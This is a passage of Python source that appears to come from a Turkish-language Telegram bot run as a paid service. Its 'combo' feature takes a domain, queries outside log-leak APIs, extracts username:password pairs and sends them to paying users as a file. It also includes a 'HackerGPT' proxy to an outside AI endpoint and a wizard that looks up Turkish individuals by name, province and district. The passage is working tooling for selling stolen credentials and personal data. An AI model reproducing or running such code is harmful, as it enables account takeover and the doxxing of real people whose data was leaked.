        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute(f"UPDATE combo_users SET {col}=? WHERE user_id=?", (val, user_id))
        conn.commit(); conn.close()
    except Exception:
        pass

def combo_get_free_used(user_id):
    return combo_get(user_id, "free_used") or 0

def combo_get_balance(user_id):
    return combo_get(user_id, "query_balance") or 0

def combo_get_total(user_id):
    return combo_get(user_id, "total_queries") or 0

def combo_can_query(user_id):
    if user_id == ADMIN_ID:
        return True, "admin"
    if combo_get_free_used(user_id) < COMBO_FREE_LIMIT:
        return True, "free"
    if combo_get_balance(user_id) > 0:
        return True, "balance"
    return False, None

def combo_use_query(user_id):
    if user_id == ADMIN_ID:
        combo_set(user_id, "total_queries", combo_get_total(user_id) + 1)
        return True, "admin"
    free_used = combo_get_free_used(user_id)
    if free_used < COMBO_FREE_LIMIT:
        combo_set(user_id, "free_used", free_used + 1)
        combo_set(user_id, "total_queries", combo_get_total(user_id) + 1)
        return True, "free"
    bal = combo_get_balance(user_id)
    if bal > 0:
        combo_set(user_id, "query_balance", bal - 1)
        combo_set(user_id, "total_queries", combo_get_total(user_id) + 1)
        return True, "balance"
    return False, None

def combo_add_balance(user_id, amount):
    cur = combo_get_balance(user_id)
    combo_set(user_id, "query_balance", cur + int(amount))

def combo_log_purchase(user_id, username, package, queries, stars):
    try:
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute(
            "INSERT INTO combo_purchases (user_id,username,package,queries,stars,date) VALUES (?,?,?,?,?,?)",
            (user_id, username or "", package, queries, stars, datetime.now().strftime("%Y-%m-%d %H:%M:%S")),
        )
        conn.commit(); conn.close()
    except Exception:
        pass

def combo_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn(f"{COMBO_PACKAGE_10} Sorgu — {COMBO_PRICE_10}", "combo_buy_10", "primary", icon="search"))
    mk.add(_btn(f"{COMBO_PACKAGE_25} Sorgu — {COMBO_PRICE_25}", "combo_buy_25", "success", icon="search"))
    mk.add(_btn(f"{COMBO_PACKAGE_50} Sorgu — {COMBO_PRICE_50}", "combo_buy_50", "primary", icon="search"))
    mk.add(_btn(f"{COMBO_PACKAGE_100} Sorgu — {COMBO_PRICE_100}", "combo_buy_100", "danger", icon="search"))
    mk.add(_btn("Geri", "goto_home", "danger", icon="back"))
    return mk

def combo_no_balance_text(user_id):
    free_left = max(0, COMBO_FREE_LIMIT - combo_get_free_used(user_id))
    bal = combo_get_balance(user_id)
    return (
        "❌ <b>Combo hakkınız kalmadı!</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        + f"🆓 Free kalan: <b>{free_left}</b>/{COMBO_FREE_LIMIT}\n"
        + f"💰 Bakiye: <b>{bal}</b>\n\n"
        + "💎 <b>Paket satın al:</b>\n"
        + f"• {COMBO_PACKAGE_10} sorgu → <b>{COMBO_PRICE_10}⭐</b>\n"
        + f"• {COMBO_PACKAGE_25} sorgu → <b>{COMBO_PRICE_25}⭐</b>\n"
        + f"• {COMBO_PACKAGE_50} sorgu → <b>{COMBO_PRICE_50}⭐</b>\n"
        + f"• {COMBO_PACKAGE_100} sorgu → <b>{COMBO_PRICE_100}⭐</b>"
    )


API_LIST = [
    {"name": "Wazely API", "url": "https://wazely.vercel.app/api/trlog?site=", "type": "wazely"},
    {"name": "Solidar API", "url": "https://solidarksystems.alwaysdata.net/log.php?url=", "type": "solidar"},
    {"name": "RootTurkey API", "url": "https://rootturkey.xyz/log?url=", "type": "rootturkey"},
]
YASAKLI = [".gov", ".edu", "cheatglobal", "spin", "bet"]

def _process_combo(msg, bot_instance):
    uid = msg.from_user.id
    raw = (msg.text or "").strip()
    if not raw:
        return
    if raw.lower() in ("iptal", "cancel", "q", "cik", "çık"):
        bot_instance.reply_to(msg, "✅ İptal edildi.")
        return
    allowed, source = combo_can_query(uid)
    if not allowed:
        bot_instance.reply_to(
            msg,
            combo_no_balance_text(uid),
            reply_markup=combo_packages_kb(),
            parse_mode="HTML",
        )
        return
    txt = raw.split()
    domain = txt[0].replace("http://", "").replace("https://", "").split("/")[0].strip()
    limit = int(txt[1]) if len(txt) > 1 and txt[1].isdigit() else None
    # Free: max 100 satir | Bakiye/Admin: sinirsiz (kullanici limit yazmazsa None)
    if source == "free":
        if limit is None or limit > COMBO_FREE_MAX_LINES:
            limit = COMBO_FREE_MAX_LINES
    # balance / admin: limit sadece kullanici yazdiysa uygulanir, yoksa sinirsiz
    try:
        sm = bot_instance.reply_to(msg, s(uid, "searching", domain=domain))
    except Exception:
        sm = bot_instance.reply_to(msg, f"🔍 {domain} aranıyor...")
    try:
        combos, err, apis = _combo_engine(domain, limit, user_id=uid)
        if err:
            try:
                bot_instance.edit_message_text(f"❌ {err}", msg.chat.id, sm.message_id)
            except Exception:
                bot_instance.send_message(msg.chat.id, f"❌ {err}")
            return
        if not combos:
            try:
                bot_instance.edit_message_text(s(uid, "no_result", domain=domain), msg.chat.id, sm.message_id)
            except Exception:
                bot_instance.send_message(msg.chat.id, f"❌ {domain} için sonuç yok.")
            return
        combo_use_query(uid)
        update_stats(uid, len(combos))
        now = datetime.now()
        fname = f"{domain}_{now.strftime('%Y%m%d_%H%M%S')}.txt"
        sep = "=" * 60
        with open(fname, "w", encoding="utf-8") as f:
            f.write(sep + "\nCyber Search — " + domain.upper() + "\n" + sep + "\n")
            f.write(f" Toplam: {len(combos)}\nTarih: {now.strftime('%d.%m.%Y %H:%M')}\n")
            f.write(f" Kaynak: {apis or '—'}\n" + sep + "\n")
            f.write("\n".join(combos))
            f.write("\n" + sep + "\n@dijitaliz\n")
        free_left = max(0, COMBO_FREE_LIMIT - combo_get_free_used(uid))
        bal = combo_get_balance(uid)
        try:
            cap = s(uid, "combo_caption", domain=domain, count=len(combos), apis=apis or "—")
        except Exception:
            cap = f"✅ {domain} | {len(combos)} hesap"
        cap = (
            str(cap) + "\n"
            + "━━━━━━━━━━━━━━━━━━━━━\n"
            + f"🆓 Free kalan: <b>{free_left}</b>/{COMBO_FREE_LIMIT}\n"
            + f"💰 Bakiye: <b>{bal}</b>"
        )
        with open(fname, "rb") as f:
            bot_instance.send_document(msg.chat.id, f, caption=cap[:1024], parse_mode="HTML")
        try:
            os.remove(fname)
        except Exception:
            pass
        try:
            bot_instance.delete_message(msg.chat.id, sm.message_id)
        except Exception:
            pass
    except Exception as e:
        print(f"[COMBO ERROR] {e}")
        try:
            bot_instance.edit_message_text(f"❌ Combo hatası: {e}", msg.chat.id, sm.message_id)
        except Exception:
            bot_instance.send_message(msg.chat.id, f"❌ Combo hatası: {e}")


def _combo_engine(domain, limit=None, user_id=None):
    for bad in YASAKLI:
        if bad in domain.lower():
            return None, f"Yasaklı domain: {bad}", None
    combos = []
    apis = []

    def _extract(line):
        line = str(line)
        m = re.search(r"://[^/]+/[^:]*:(.+?):(.+)$", line)
        if m:
            return m.group(1).strip(), m.group(2).strip()
        parts = line.split(":")
        if len(parts) >= 2:
            return parts[-2].strip(), parts[-1].strip()
        return None, None

    # Secili API veya tumu
    pref = api_pref(user_id) if user_id is not None else -1
    if pref is not None and pref >= 0 and pref < len(API_LIST):
        selected = [API_LIST[pref]]
    else:
        selected = list(API_LIST)

    for api in selected:
        try:
            r = requests.get(
                api["url"] + domain,
                headers={"User-Agent": "Mozilla/5.0"},
                timeout=12,
                verify=False,
            )
            if r.status_code != 200:
                continue
            data = r.json()
            lines = []
            if api["type"] == "wazely":
                lines = data.get("foundLines", []) or data.get("loglar", []) or []
            elif api["type"] == "solidar":
                lines = data.get("sonuclar", []) or data.get("loglar", []) or []
            elif api["type"] == "rootturkey":
                raw = data.get("data", "") if isinstance(data, dict) else r.text
                lines = raw.split("\n") if isinstance(raw, str) else (raw or [])
            else:
                if isinstance(data, dict):
                    lines = data.get("loglar") or data.get("foundLines") or data.get("sonuclar") or []
                elif isinstance(data, list):
                    lines = data
            for l in lines:
                u, pw = _extract(l)
                if u and pw:
                    combos.append(f"{u}:{pw}")
            apis.append(api["name"])
        except Exception as e:
            print(f"[COMBO API] {api.get('name')}: {e}")
            pass
    uniq = list(dict.fromkeys(combos))  # sirali unique
    if limit is not None:
        uniq = uniq[: int(limit)]
    return uniq, None, " + ".join(apis) if apis else None


def _ai_clean_branding(text):
    if not text:
        return text
    s = str(text)
    for a, b in [
        ("DARK LMNx9", "dijitaliz"), ("DARK LMNX9", "dijitaliz"),
        ("@x_LMNx9", "@dijitaliz"), ("@x_lmnx9", "@dijitaliz"),
        ("lmnx9.shop", "dijitaliz"), ("api.lmnx9.shop", "dijitaliz"),
        ("LMNx9", "dijitaliz"), ("LMNX9", "dijitaliz"),
        ("@jessy_php", "@dijitaliz"), ("jessy_php", "dijitaliz"),
        ("@Jessy_php", "@dijitaliz"), ("Jessy_php", "dijitaliz"),
    ]:
        s = s.replace(a, b)
    return s


def _ai_extract_reply(data):
    """API cevabindan dogal metin cikar."""
    if data is None:
        return None
    if isinstance(data, str):
        return _ai_clean_branding(data.strip())
    if isinstance(data, dict):
        for k in ("reply", "response", "answer", "message", "result", "output", "text", "content", "sukhi"):
            v = data.get(k)
            if isinstance(v, str) and v.strip():
                return _ai_clean_branding(v.strip())
            if isinstance(v, dict):
                inner = _ai_extract_reply(v)
                if inner:
                    return inner
        # nested data
        if "data" in data:
            return _ai_extract_reply(data["data"])
    return _ai_clean_branding(str(data))


def _ai_send_chat_chunks(bot_instance, chat_id, text, reply_markup=None):
    """Uzun cevabi parcala; kod bloklarini dosya olarak gonder."""
    text = _ai_clean_branding(text or "")
    if not text.strip():
        bot_instance.send_message(chat_id, "Cevap bos geldi, tekrar dene.")
        return

    pattern = re.compile(r"```(\w*)\n([\s\S]*?)```")
    pos = 0
    sent_any = False
    for m in pattern.finditer(text):
        # onceki duz metin
        before = text[pos:m.start()].strip()
        if before:
            while len(before) > 3500:
                bot_instance.send_message(chat_id, before[:3500])
                before = before[3500:]
                sent_any = True
            if before:
                bot_instance.send_message(chat_id, before)
                sent_any = True
        lang = (m.group(1) or "txt").strip().lower() or "txt"
        code = m.group(2) or ""
        ext_map = {
            "python": "py", "py": "py", "javascript": "js", "js": "js",
            "html": "html", "css": "css", "json": "json", "bash": "sh",
            "shell": "sh", "sh": "sh", "sql": "sql", "php": "php",
            "c": "c", "cpp": "cpp", "java": "java", "go": "go",
            "rust": "rs", "txt": "txt", "xml": "xml", "yaml": "yml",
            "typescript": "ts", "ts": "ts",
        }
        ext = ext_map.get(lang, "txt")
        fname = f"code_{datetime.now().strftime('%H%M%S')}.{ext}"
        try:
            import io
            buf = io.BytesIO(code.encode("utf-8"))
            buf.name = fname
            bot_instance.send_document(chat_id, buf, caption=f"📄 {fname}")
            sent_any = True
        except Exception:
            bot_instance.send_message(
                chat_id,
                f"<pre>{html.escape(code[:3500])}</pre>",
                parse_mode="HTML",
            )
            sent_any = True
        pos = m.end()

    rest = text[pos:].strip()
    if rest:
        while len(rest) > 3500:
            bot_instance.send_message(chat_id, rest[:3500])
            rest = rest[3500:]
            sent_any = True
        if rest:
            bot_instance.send_message(chat_id, rest, reply_markup=reply_markup)
            sent_any = True
    elif reply_markup and sent_any:
        bot_instance.send_message(chat_id, "Devam etmek ister misin?", reply_markup=reply_markup)
    elif not sent_any:
        bot_instance.send_message(chat_id, text[:4000], reply_markup=reply_markup)


def _hackergpt_kb():
    mk = InlineKeyboardMarkup(row_width=2)
    mk.add(_btn("Devam et", "hackergpt_continue", icon="check"), _btn("Bitir", "hackergpt_end", icon="cancel"))
    mk.add(_btn("Araçlar", "goto_tools", icon="tools"))
    return mk


def _process_hackergpt(msg, bot_instance):
    uid = msg.from_user.id
    if enforce_ban(uid):
        bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML")
        return
    text = (msg.text or "").strip()
    if not text:
        return
    if text.lower() in ("iptal", "cancel", "q", "bitir", "stop"):
        USER_STATES.pop(uid, None)
        bot_instance.reply_to(msg, "Sohbet kapandi.")
        return
    wait = bot_instance.reply_to(msg, "💀 dusunuyor...")
    try:
        url = HACKER_GPT_URL + quote(text, safe="")
        r = requests.get(url, headers={"User-Agent": "Mozilla/5.0"}, timeout=90, verify=False)
        data = None
        try:
            data = r.json()
        except Exception:
            data = r.text
        reply = _ai_extract_reply(data)
        if not reply:
            reply = "Bir sey diyemedim, baska turlu sor."
        try:
            bot_instance.delete_message(msg.chat.id, wait.message_id)
        except Exception:
            pass
        _ai_send_chat_chunks(bot_instance, msg.chat.id, reply, reply_markup=_hackergpt_kb())
        # sohbet devam
        USER_STATES[uid] = {"action": "hackergpt_chat"}
        try:
            register_step(bot_instance, msg, lambda m: _process_hackergpt(m, bot_instance))
        except Exception:
            pass
    except Exception as e:
        try:
            bot_instance.edit_message_text(f"Hata: {e}", msg.chat.id, wait.message_id)
        except Exception:
            bot_instance.send_message(msg.chat.id, f"Hata: {e}")


def _process_3dlogo(msg, bot_instance):
    uid = msg.from_user.id
    if enforce_ban(uid):
        bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML")
        return
    prompt = (msg.text or "").strip()
    if not prompt or prompt.lower() in ("iptal", "cancel", "q"):
        bot_instance.reply_to(msg, "Iptal.")
        return
    wait = bot_instance.reply_to(msg, "🎨 logo hazirlaniyor...")
    try:
        url = AI_3D_LOGO_URL + quote(prompt, safe="")
        r = requests.get(url, headers={"User-Agent": "Mozilla/5.0"}, timeout=120, verify=False)
        data = {}
        try:
            data = r.json()
        except Exception:
            data = {}
        data = _lmnx_sanitize(data) if isinstance(data, (dict, list)) else data
        images = []
        if isinstance(data, dict):
            for k in ("images", "image", "url", "result", "output"):
                v = data.get(k)
                if isinstance(v, list):
                    images.extend([x for x in v if isinstance(x, str) and x.startswith("http")])
                elif isinstance(v, str) and v.startswith("http"):
                    images.append(v)
        # regex fallback
        if not images:
            images = re.findall(r"https?://[^\s\"']+\.(?:webp|png|jpg|jpeg|gif)", r.text or "", flags=re.I)
            if not images:
                images = re.findall(r"https?://cdn\.photoroom\.com[^\s\"']+", r.text or "")
        if not images:
            try:
                bot_instance.edit_message_text("Fotograf bulunamadi, promptu degistirip dene.", msg.chat.id, wait.message_id)
            except Exception:
                bot_instance.send_message(msg.chat.id, "Fotograf bulunamadi.")
            return
        try:
            bot_instance.delete_message(msg.chat.id, wait.message_id)
        except Exception:
            pass
        for i, img in enumerate(images[:4], 1):
            try:
                bot_instance.send_photo(
                    msg.chat.id, img,
                    caption=f"🎨 3D Logo {i}/{min(len(images),4)}\n📌 {html.escape(prompt[:80])}\n👨‍💻 @dijitaliz",
                    parse_mode="HTML",
                )
            except Exception as e:
                bot_instance.send_message(msg.chat.id, f"Gorsel {i} gonderilemedi: {e}\n{img}")
    except Exception as e:
        try:
            bot_instance.edit_message_text(f"Hata: {e}", msg.chat.id, wait.message_id)
        except Exception:
            bot_instance.send_message(msg.chat.id, f"Hata: {e}")


def _process_aivideo(msg, bot_instance):
    uid = msg.from_user.id
    if enforce_ban(uid):
        bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML")
        return
    prompt = (msg.text or "").strip()
    if not prompt or prompt.lower() in ("iptal", "cancel", "q"):
        bot_instance.reply_to(msg, "Iptal.")
        return
    wait = bot_instance.reply_to(msg, "🎬 video hazirlaniyor, biraz surebilir...")
    try:
        url = AI_VIDEO_URL + quote(prompt, safe="")
        r = requests.get(url, headers={"User-Agent": "Mozilla/5.0"}, timeout=180, verify=False)
        data = {}
        try:
            data = r.json()
        except Exception:
            data = {}
        if isinstance(data, (dict, list)):
            data = _lmnx_sanitize(data)
        video_url = None
        if isinstance(data, dict):
            for k in ("url", "video", "video_url", "result", "link", "output"):
                v = data.get(k)
                if isinstance(v, str) and v.startswith("http"):
                    video_url = v
                    break
        if not video_url:
            m = re.search(r"https?://[^\s\"']+\.mp4", r.text or "", flags=re.I)
            if m:
                video_url = m.group(0)
        if not video_url:
            try:
                bot_instance.edit_message_text("Video URL bulunamadi.", msg.chat.id, wait.message_id)
            except Exception:
                bot_instance.send_message(msg.chat.id, "Video bulunamadi.")
            return
        try:
            bot_instance.delete_message(msg.chat.id, wait.message_id)
        except Exception:
            pass
        # once URL ile dene
        try:
            bot_instance.send_video(
                msg.chat.id,
                video_url,
                caption=f"🎬 AI Video\n📌 {html.escape(prompt[:80])}\n👨‍💻 @dijitaliz",
                parse_mode="HTML",
                timeout=120,
            )
        except Exception:
            # indirip dosya olarak gonder
            try:
                vr = requests.get(video_url, timeout=120, verify=False)
                import io
                buf = io.BytesIO(vr.content)
                buf.name = "ai_video.mp4"
                bot_instance.send_video(
                    msg.chat.id, buf,
                    caption=f"🎬 AI Video\n📌 {html.escape(prompt[:80])}\n👨‍💻 @dijitaliz",
                    parse_mode="HTML",
                    timeout=120,
                )
            except Exception as e2:
                bot_instance.send_message(
                    msg.chat.id,
                    f"Video gonderilemedi, link:\n{video_url}\n\n{e2}"
                )
    except Exception as e:
        try:
            bot_instance.edit_message_text(f"Hata: {e}", msg.chat.id, wait.message_id)
        except Exception:
            bot_instance.send_message(msg.chat.id, f"Hata: {e}")


def _process_lmnx_step(msg, key, bot_instance):
    uid = msg.from_user.id
    if enforce_ban(uid):
        bot_instance.reply_to(msg, ban_block_message(uid), parse_mode="HTML")
        return
    text = (msg.text or "").strip()
    st = USER_STATES.get(uid) or {}
    act = str(st.get("action") or "")
    # Sadece baska servis state'i varsa yoksay
    if act and not act.startswith("lmnx_") and act not in (f"lmnx_{key}",):
        return
    clear_user_flow(bot_instance, uid, msg.chat.id)
    if text.lower() in ("iptal", "cancel", "q", "cik", "çık"):
        bot_instance.reply_to(msg, "✅ İptal edildi.")
        return
    if not lmnx_can_use(uid, key):
        bot_instance.reply_to(msg, f"💎 SearchX Premium gerekli")
        return
    sm = bot_instance.reply_to(msg, "⏳ Sorgulanıyor...")
    # Arka planda calistir — polling/thread kilitlenmesin
    threading.Thread(
        target=_process_lmnx,
        args=(msg, key, text, bot_instance, sm),
        daemon=True,
    ).start()


def _process_lmnx(msg, key, text, bot_instance, sm=None):
    uid = msg.from_user.id if hasattr(msg, "from_user") else 0
    chat_id = msg.chat.id
    info = LMNX_APIS.get(key)
    if not info:
        try:
            if sm:
                bot_instance.edit_message_text("❌ Geçersiz araç.", chat_id, sm.message_id)
        except Exception:
            pass
        return
    url_t, name, prompt, cat, free = info
    v = (text or "").strip()
    v2 = ""
    dual = ("lmnx_port", "lmnx_bcryptv", "lmnx_argon2v", "lmnx_hmac", "lmnx_xor", "lmnx_aescbc", "lmnx_aesgcm")
    if key in dual:
        parts = v.split(None, 1)
        if len(parts) < 2:
            try:
                if sm:
                    bot_instance.edit_message_text("❌ İki değer gerekli (boşlukla ayır).", chat_id, sm.message_id)
                else:
                    bot_instance.send_message(chat_id, "❌ İki değer gerekli.")
            except Exception:
                pass
            return
        v, v2 = parts[0], parts[1]

    def _fail(txt):
        try:
            if sm:
                bot_instance.edit_message_text(txt[:4000], chat_id, sm.message_id, parse_mode="HTML")
            else:
                bot_instance.send_message(chat_id, txt[:4000], parse_mode="HTML")
        except Exception:
            try:
                bot_instance.send_message(chat_id, txt[:4000])
            except Exception:
                pass

    try:
        if "{v}" in url_t:
            url = url_t.replace("{v}", quote(v, safe="")).replace("{v2}", quote(v2, safe=""))
        else:
            url = url_t
        try:
            r = requests.get(
                url,
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36", "Accept": "application/json, text/plain, */*"},
                timeout=(8, 25),
                verify=False,
            )
        except requests.exceptions.Timeout:
            _fail("⏳ <b>API zaman aşımı</b>\nSunucu 25 sn içinde yanıt vermedi.\nTekrar dene.")
            return
        except requests.exceptions.ConnectionError as e:
            _fail("🔌 <b>API bağlantı hatası</b>\nSearchX sunucusuna ulaşılamıyor.\nBiraz sonra tekrar dene.")
            print(f"[LMNX CONN] {key}: {e}")
            return
        except Exception as e:
            _fail(f"❌ Bağlantı: {html.escape(str(e)[:200])}")
            return

        body = r.text or ""
        if r.status_code >= 400:
            _fail(f"❌ API HTTP {r.status_code}\n<code>{html.escape(body[:300])}</code>")
            return
        data = None
        try:
            data = r.json()
        except Exception:
            data = {"result": body[:4000]} if body.strip() else None
        if data is None:
            _fail("❌ Boş yanıt.")
            return
        if isinstance(data, dict) and data.get("error"):
            err = str(data.get("error"))
            low = err.lower()
            if "too many" in low or "rate" in low:
                msg_err = "⚠️ Çok fazla istek. Biraz bekleyip tekrar dene."
            elif "trial" in low:
                msg_err = "⚠️ API deneme süresi bitmiş."
            else:
                msg_err = f"⚠️ {html.escape(err[:300])}"
            _fail(msg_err)
            return
        data = _lmnx_sanitize(data)
        queried = (v + (" " + v2 if v2 else "")).strip()
        out = _lmnx_format_text(name, queried, data)
        fname = f"SearchX_{key}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        try:
            import io
            buf = io.BytesIO(out.encode("utf-8"))
            buf.name = fname
            bot_instance.send_document(
                chat_id,
                buf,
                caption=f"🛠 <b>{html.escape(name)}</b>\n👨‍💻 @dijitaliz",
                parse_mode="HTML",
            )
            if sm:
                try:
                    bot_instance.delete_message(chat_id, sm.message_id)
                except Exception:
                    pass
        except Exception as e:
            short = out if len(out) < 3500 else out[:3500] + "\n..."
            try:
                if sm:
                    bot_instance.edit_message_text(
                        f"<pre>{html.escape(short)}</pre>",
                        chat_id, sm.message_id, parse_mode="HTML"
                    )
                else:
                    bot_instance.send_message(chat_id, f"<pre>{html.escape(short)}</pre>", parse_mode="HTML")
            except Exception:
                bot_instance.send_message(chat_id, short[:4000])
            print(f"[LMNX SEND] {e}")
    except Exception as e:
        print(f"[LMNX FATAL] {key}: {e}")
        _fail(f"❌ Hata: {html.escape(str(e)[:250])}")



def _admin_lmnx_give_user(msg, bot_instance):
    """Eski akis: varsayilan 30 gun."""
    _admin_sx_give_user(msg, bot_instance, days=30)


def _admin_sx_give_user(msg, bot_instance, days=30):
    if msg.from_user.id != ADMIN_ID:
        return
    tid, tuname = _resolve_target((msg.text or "").strip())
    if not tid:
        bot_instance.reply_to(msg, "❌ Kullanici bulunamadi! ID veya @username gir.")
        return
    add_user(tid, tuname or "", "")
    label = {1: "1 Günlük", 7: "1 Haftalık", 30: "1 Aylık", 0: "Ömür boyu"}.get(int(days), f"{days} gün")
    # days=0 => omur boyu
    d = None if int(days) == 0 else int(days)
    if set_premium_lmnx(tid, tuname or str(tid), days=d, package_label=f"Admin SearchX {label}"):
        left = searchx_premium_left(tid)
        bot_instance.reply_to(
            msg,
            f"✅ <b>SearchX 😈 Premium verildi!</b>\n"
            f"📦 Paket: <b>{label}</b>\n"
            f"⏱ Süre: <b>{left}</b>\n"
            f"👤 @{tuname or tid}\n"
            f"🆔 <code>{tid}</code>",
            parse_mode="HTML"
        )
        try:
            bot_instance.send_message(
                tid,
                f"🎁 Admin sana <b>SearchX 😈 Premium</b> verdi!\n"
                f"📦 Paket: <b>{label}</b>\n"
                f"⏱ Süre: <b>{left}</b>",
                parse_mode="HTML"
            )
        except Exception:
            pass
    else:
        bot_instance.reply_to(msg, "❌ Verilemedi.")




# ══════════════════════════════════════════════════════════════
#  Ad Soyad — adım adım (Ad → Soyad → İl → İlçe)
# ══════════════════════════════════════════════════════════════
def _adsoyad_cancel_kb():
    mk = InlineKeyboardMarkup()
    mk.add(_btn("Iptal", "adsoyad_cancel", "danger", icon="back"))
    return mk

def _adsoyad_confirm_kb(step):
    """step: ad | soyad | il | ilce"""
    mk = InlineKeyboardMarkup(row_width=2)
    mk.add(
        _btn("Onayla", f"adsoyad_ok_{step}", "success", icon="search"),
        _btn("Duzelt", f"adsoyad_fix_{step}", "primary", icon="search"),
    )
    mk.add(_btn("Iptal", "adsoyad_cancel", "danger", icon="back"))
    return mk

def _adsoyad_il_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn("Bilmiyorum", "adsoyad_skip_il", "primary", icon="search"))
    mk.add(_btn("Iptal", "adsoyad_cancel", "danger", icon="back"))
    return mk

def _adsoyad_ilce_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn("Bilmiyorum", "adsoyad_skip_ilce", "primary", icon="search"))
    mk.add(_btn("Iptal", "adsoyad_cancel", "danger", icon="back"))
    return mk

def _start_adsoyad_wizard(chat_id, uid, bot_instance):
    """Ad Soyad sihirbazını başlat."""
    if not turkey_can_query(uid) and uid != ADMIN_ID:
        bot_instance.send_message(
            chat_id, turkey_no_balance_text(uid),
            reply_markup=turkey_packages_kb(), parse_mode="HTML",
        )
        return
    USER_STATES[uid] = {
        "action": "adsoyad_wizard",
        "step": "ad",
        "ad": "", "soyad": "", "il": "", "ilce": "",
        "_ts": time.time(),
    }
    bot_instance.send_message(
        chat_id,
        "👤 <b>Ad Soyad Sorgusu</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"{turkey_status_text(uid)}\n\n"
        "📝 <b>1/4 — Ad</b>\n"
        "Adınızı yazın (tek veya iki isim olabilir).\n"
        "Örnek: <code>Ali</code> veya <code>Ali Veli</code> veya <code>Hamam Can</code>",
        parse_mode="HTML",
        reply_markup=_adsoyad_cancel_kb(),
    )
    # next text message will be handled in main message handler via state

def _adsoyad_ask_soyad(chat_id, uid, bot_instance):
    st = USER_STATES.get(uid) or {}
    st["step"] = "soyad"
    USER_STATES[uid] = st
    bot_instance.send_message(
        chat_id,
        f"✅ Ad: <b>{html.escape(st.get('ad',''))}</b>\n\n"
        "📝 <b>2/4 — Soyad</b>\n"
        "Soyadınızı yazın.\n"
        "Örnek: <code>Yılmaz</code>",
        parse_mode="HTML",
        reply_markup=_adsoyad_cancel_kb(),
    )

def _adsoyad_ask_il(chat_id, uid, bot_instance):
    st = USER_STATES.get(uid) or {}
    st["step"] = "il"
    USER_STATES[uid] = st
    bot_instance.send_message(
        chat_id,
        f"✅ Ad: <b>{html.escape(st.get('ad',''))}</b>\n"
        f"✅ Soyad: <b>{html.escape(st.get('soyad',''))}</b>\n\n"
        "📝 <b>3/4 — İl</b>\n"
        "İl yazın veya bilmiyorsanız butona basın.\n"
        "Örnek: <code>İSTANBUL</code> / <code>MANİSA</code>",
        parse_mode="HTML",
        reply_markup=_adsoyad_il_kb(),
    )

def _adsoyad_ask_ilce(chat_id, uid, bot_instance):
    st = USER_STATES.get(uid) or {}
    st["step"] = "ilce"
    USER_STATES[uid] = st
    il_txt = st.get("il") or "—"
    bot_instance.send_message(
        chat_id,
        f"✅ Ad: <b>{html.escape(st.get('ad',''))}</b>\n"
        f"✅ Soyad: <b>{html.escape(st.get('soyad',''))}</b>\n"
        f"✅ İl: <b>{html.escape(il_txt)}</b>\n\n"
        "📝 <b>4/4 — İlçe</b>\n"
        "İlçe yazın veya bilmiyorsanız butona basın.\n"
        "Örnek: <code>KADIKÖY</code> / <code>YUNUSEMRE</code>",
        parse_mode="HTML",
        reply_markup=_adsoyad_ilce_kb(),
    )

def _adsoyad_run_query(chat_id, uid, bot_instance, msg=None):
    """Toplanan verilerle API çağır."""
    st = USER_STATES.pop(uid, {}) or {}
    ad = (st.get("ad") or "").strip()
    soyad = (st.get("soyad") or "").strip()
    il = (st.get("il") or "").strip()
    ilce = (st.get("ilce") or "").strip()
    if not ad or not soyad:
        bot_instance.send_message(chat_id, "❌ Ad ve soyad zorunlu.")
        return
    if not turkey_can_query(uid) and uid != ADMIN_ID:
        bot_instance.send_message(
            chat_id, turkey_no_balance_text(uid),
            reply_markup=turkey_packages_kb(), parse_mode="HTML",
        )
        return
    if not turkey_use_query(uid):
        bot_instance.send_message(
            chat_id, turkey_no_balance_text(uid),
            reply_markup=turkey_packages_kb(), parse_mode="HTML",
        )
        return
    qparams = {"ad": ad, "soyad": soyad}
    if il:
        qparams["il"] = il.upper()
    if ilce:
        qparams["ilce"] = ilce.upper()
    param_show = f"{ad} {soyad}"
    if il:
        param_show += f", {il}"
    if ilce:
        param_show += f", {ilce}"
    sm = bot_instance.send_message(chat_id, "⏳ Sorgulanıyor...")
    url = turkey_build_url("adsoyad", qparams)
    data, err = _api_get(url)
    if err:
        try:
            bot_instance.edit_message_text(err, chat_id, sm.message_id)
        except Exception:
            bot_instance.send_message(chat_id, err)
        return
    l = lang(uid)
    title = f"{TURKIYE_API['adsoyad']['icon']} {TURKIYE_API['adsoyad'].get(l, TURKIYE_API['adsoyad']['tr'])}"
    result = _fmt_generic(title, data, param_show, "Türkiye Sorgu")
    _send_txt_result(
        chat_id, sm.message_id, bot_instance,
        f"Turkey_adsoyad_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", result,
        s(uid, "tr_caption", tool="ADSOYAD", param=param_show,
          date=datetime.now().strftime("%d.%m.%Y %H:%M")),
    )


def _handle_adsoyad_text(msg, bot_instance):
    """Wizard sırasında gelen metin mesajları."""
    uid = msg.from_user.id
    chat_id = msg.chat.id
    st = USER_STATES.get(uid) or {}
    if st.get("action") != "adsoyad_wizard":
        return False
    text = (msg.text or "").strip()
    if not text:
        bot_instance.reply_to(msg, "❌ Boş olamaz, tekrar yazın.")
        return True
    step = st.get("step")
    if step == "ad":
        # çok isimli ad desteklenir: Ali Veli, Hamam Can vb.
        st["ad"] = text
        st["step"] = "ad_confirm"
        USER_STATES[uid] = st
        bot_instance.reply_to(
            msg,
            f"👤 Ad olarak kaydedildi:\n<code>{html.escape(text)}</code>\n\nOnaylıyor musunuz?",
            parse_mode="HTML",
            reply_markup=_adsoyad_confirm_kb("ad"),
        )
        return True
    if step == "soyad":
        st["soyad"] = text
        st["step"] = "soyad_confirm"
        USER_STATES[uid] = st
        bot_instance.reply_to(
            msg,
            f"👤 Soyad olarak kaydedildi:\n<code>{html.escape(text)}</code>\n\nOnaylıyor musunuz?",
            parse_mode="HTML",
            reply_markup=_adsoyad_confirm_kb("soyad"),
        )
        return True
    if step == "il":
